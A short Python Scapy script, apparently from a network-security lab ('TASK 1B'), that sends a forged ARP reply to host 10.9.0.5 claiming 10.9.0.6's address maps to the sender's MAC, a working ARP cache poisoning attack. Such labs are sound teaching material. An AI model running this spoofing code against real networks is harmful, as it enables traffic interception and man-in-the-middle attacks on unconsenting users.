#!/usr/bin/python3

from scapy.all import *

# TASK 1B

TARGET_IP = "10.9.0.5"
FAKE_IP = "10.9.0.6"
MY_IP = get_if_addr(conf.iface)
MY_MAC = get_if_hwaddr(conf.iface)

arp = ARP()
arp.psrc = FAKE_IP
arp.hwsrc = MY_MAC
arp.pdst = TARGET_IP
arp.hwdst = getmacbyip(TARGET_IP)
arp.op = 2
send(arp, verbose=False)
print("TASK-1B Complete!!")
